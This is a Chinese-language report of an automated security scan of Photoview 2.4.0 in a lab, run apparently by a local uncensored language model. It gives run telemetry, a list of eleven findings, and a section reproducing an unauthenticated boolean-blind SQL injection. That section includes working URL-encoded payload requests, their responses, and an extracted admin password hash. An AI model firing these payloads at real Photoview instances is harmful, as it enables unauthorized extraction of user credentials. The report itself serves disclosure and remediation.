# Photoview 2.4.0 — 本地 Qwen4-35B-A3B 实测汇总与核心 SQL 注入利用节选

> **运行标识：** `photoview-qwen4-conc4`（`shannon-local-opt` 优化分支）  
> **测试靶机：** `http://host.docker.internal:4800`（Photoview `v2.4.0`）  
> **本地模型：** `dealignai/Qwen4-35B-A3B-UNCENSORED-GGUF:A3B-Q4_K_M`（本地 OpenAI 兼容端点，**\$0 API 成本**）  
> **最终状态：** `completed`（CLI exit `0`）· **KV Cache 命中率：** `93.8%` · **被动上下文压缩：** `0` 次  
> **整理说明：** 该次早期测试跑在 `finding-collector.ts` 占位符拦截护栏合入前，原始产出中包含 11 条真实可利用漏洞与 1 条占位测试桩（`AUTH-01`）；本样例已剔除该测试桩（该问题也直接推动了 `PlaceholderContentError` 拒收机制与空结果 fail-closed 护栏落地）。

---

## 1. 执行效率与优化遥测对比

| 指标 | 优化前本地基线（`photoview-run2-conc8`） | 优化后分支（`photoview-qwen4-conc4`） |
| --- | ---: | ---: |
| 扫描最终状态 | `failed` | **`completed`** |
| API 调用成本 | \$0（本地） | **\$0（本地）** |
| 总输入 Token（Combined Input） | `10,109,449` | **`9,591,776`** |
| 总输出 Token（Combined Output） | `8,791,801` | **`3,322,249`**（**下降 62.2%**） |
| KV Cache 命中率 | `96.3%` | **`93.8%`** |
| 被动上下文压缩次数 | — | **`0`** |
| 主动结构化状态接力（`save_working_state`） | — | **`103`** |
| 磁盘指针回读（`read_tool_output`） | — | **`76`** |
| 符号导航调用（`get_file_outline` / `find_symbol` / `find_references`） | — | **`80`**（`17 / 22 / 41`） |
| Stage-0 Codemap（0 LLM Token） | — | **`402` 个文件、`38,827` LOC、`1,186` 个符号、`151` 个 Semgrep Sink、`89` 条路由** |
| Capella Agentic SAST | — | **`10/10` 阶段全部 `succeeded`（产出 `24` 条 `capella.sarif` 候选）** |

---

## 2. 已证实可利用漏洞清单（11 条真实漏洞）

- **INJ-01（High —— 对应上游 CVSS 9.8 Critical `PR #1453`）：** `GET /api/download/album/{album_id}/{media_purpose}` 路由 `album_id` 路径参数存在未授权预认证 SQL 注入（`api/routes/downloads.go:25`）
- **AUTH-02（High）：** 访问令牌缺少服务端吊销 / 失效机制
- **AUTH-04（Medium）：** `authorizeUser` 登录 GraphQL Mutation 缺少速率限制与爆破锁定
- **AUTH-05（Medium）：** 分享令牌（Share Token）过期时间戳未在服务端强制校验
- **AUTH-06（Medium）：** `share-token-pw` Cookie 明文存储分享密码且未开启 `HttpOnly`
- **AUTH-03（High）：** `shareAlbum` Mutation 缺少相册所有权归属校验
- **AUTHZ-01（Medium）：** `favoriteMedia` Mutation 缺少对象级越权校验（IDOR）
- **MISC-01（Medium）：** GraphQL `album.owner` Resolver 存在未捕获空指针 Panic
- **MISC-02（Medium）：** 登录与分享口令校验接口均缺乏限流保护
- **MISC-03（Medium）：** `shareToken` Resolver 处理受密码保护 Token 且 `password=null` 时触发空指针解引用
- **MISC-04（Low）：** 分享密码 Cookie 写入未转义且使用 `\w+` 正则回读解析

---

## 3. 核心漏洞利用实证节选（`INJ-01`：未授权 SQL 注入脱库）

> 下列请求与结果全部由本地 `Qwen4-35B-A3B` 自主完成漏洞分析、构造无 Cookie SQLite 布尔盲注脚本并打靶验证。

- **漏洞位置：** `GET /api/download/album/{album_id}/{media_purpose}`（`api/routes/downloads.go:25`）
- **认证状态：** `Unauthenticated`（`db.Find(&album, albumID)` 在第 25 行执行，早于第 30 行的 `authenticateAlbum` 鉴权检查）
- **根因原理：** 路由参数 `album_id` 为字符串类型且直接作为唯一条件参数传入 `GORM v1.25.9` 的 `db.Find(&album, albumID)`；`BuildCondition` 将非纯数字单字符串构造为 `clause.Expr{SQL: s, Vars: nil}` 并原样拼接进 `WHERE` 子句。
- **实测脱库成果：** 无任何登录凭据条件下完成 SQLite 3.45.1 指纹识别、全部 **15 张数据表**枚举、`users` 表建表 DDL 与全量行提取（含 `admin` 账户完整 60 字符 bcrypt 密码哈希 `$2a$12$RHOtvYBUgLDdrlvjMEUQC.QKxhjawanUcYjMUG6CX/UeE61Nd0oZC`）以及实时行数统计。

**关键布尔盲注控制探测请求（无 Cookie）：**

```http
GET /api/download/album/abc/cover HTTP/1.1
Host: host.docker.internal:4800
-> HTTP 404   ('abc' 被当作 SQL 列名解析失败，证明存在原始 SQL 注入点)

GET /api/download/album/1%20AND%20iif((SELECT%20length(password)%20FROM%20users%20WHERE%20username=%27admin%27)=60,%20json(%27%7B%7D%27),%20json(%27%7Boops%27))%20HTTP/1.1
Host: host.docker.internal:4800
-> HTTP 403   (条件为真：admin 密码哈希长度为 60)

GET /api/download/album/1%20AND%20iif((SELECT%20length(password)%20FROM%20users%20WHERE%20username=%27admin%27)=59,%20json(%27%7B%7D%27),%20json(%27%7Boops%27))%20HTTP/1.1
Host: host.docker.internal:4800
-> HTTP 404   (条件为假：惰性求值触发运行时 json 解析报错)
```

**修复建议：**
1. 将 `api/routes/downloads.go:25` 改为参数化绑定查询：校验证实 `album_id` 为正整数后使用 `db.Where("id = ?", albumID).Find(&album)` 或 `db.First(&album, "id = ?", albumID)`，禁止将路径字符串直接作为单参传入 `Find()`。
2. 将第 30 行的 `authenticateAlbum` 鉴权校验前置到数据库查询之前。
